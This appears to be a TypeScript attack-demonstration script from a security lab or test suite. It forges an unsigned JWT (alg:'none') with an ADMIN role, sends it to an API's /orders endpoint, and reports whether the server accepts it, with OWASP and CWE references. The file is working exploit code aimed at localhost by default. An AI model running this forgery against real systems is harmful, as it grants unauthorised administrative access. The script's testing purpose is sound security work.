// scripts/attacks/01-algorithm-confusion.ts
// Scénario 1 — Algorithm Confusion Attack (OWASP API2 / CWE-287)
// Forge un token JWT avec alg:'none' sans connaitre le secret

import { Buffer } from 'buffer';

const API_BASE = process.env['API_BASE'] ?? 'http://localhost:3000';

function encodeBase64Url(obj: object): string {
  return Buffer.from(JSON.stringify(obj))
    .toString('base64')
    .replace(/=/g, '').replace(/\+/g, '-').replace(/\//g, '_');
}

async function attackAlgorithmConfusion(): Promise<void> {
  console.log('\n=== SCÉNARIO 1 : Algorithm Confusion Attack ===\n');

  // Étape 1 : connexion légitime pour observer la structure d'un token
  const loginRes = await fetch(`${API_BASE}/auth/login`, {
    method:  'POST',
    headers: { 'Content-Type': 'application/json' },
    body:    JSON.stringify({ email: 'alice@example.com', password: 'password123' }),
  });
  const body = await loginRes.json() as { access_token?: string };
  if (!body.access_token) {
    console.log('[1] ✅  Mode sécurisé détecté : token absent du body (cookie httpOnly).');
    console.log('    Algorithm Confusion sans objet — aucun token à intercepter côté client.');
    return;
  }
  const access_token = body.access_token;
  console.log('[1] Token légitime obtenu :', access_token.substring(0, 40) + '...');

  // Étape 2 : décodage du payload (sans vérification de signature)
  const [, payloadB64] = access_token.split('.');
  const originalPayload = JSON.parse(
    Buffer.from(payloadB64 ?? '', 'base64url').toString()
  ) as Record<string, unknown>;
  console.log('[2] Payload décodé :', originalPayload);

  // Étape 3 : forger un nouveau token avec alg:'none' et rôle ADMIN
  const forgedHeader  = encodeBase64Url({ alg: 'none', typ: 'JWT' });
  const forgedPayload = encodeBase64Url({
    ...originalPayload,
    sub:   999,            // ID arbitraire
    role:  'ADMIN',        // Élévation de privilèges
    email: 'attacker@evil.com',
    iat:   Math.floor(Date.now() / 1000),
    exp:   Math.floor(Date.now() / 1000) + 86400,
  });
  const forgedToken = `${forgedHeader}.${forgedPayload}.`;
  console.log('\n[3] Token forgé (alg:none, ADMIN) :');
  console.log('    ' + forgedToken.substring(0, 80) + '...');

  // Étape 4 : tentative d'accès avec le token forgé
  const attackRes = await fetch(`${API_BASE}/orders`, {
    headers: { Authorization: `Bearer ${forgedToken}` },
  });
  const result = await attackRes.json();
  console.log(`\n[4] Résultat HTTP ${attackRes.status} :`, JSON.stringify(result, null, 2));

  if (attackRes.status === 200) {
    console.log('\n❌  ATTAQUE RÉUSSIE — Le serveur a accepté le token forgé !');
    console.log('    Catégorie : OWASP API2 — Broken Authentication');
    console.log('    CWE-287 : Improper Authentication');
  } else {
    console.log('\n✅  Attaque rejetée — Le serveur valide l\'algorithme');
  }
}

attackAlgorithmConfusion().catch(console.error);
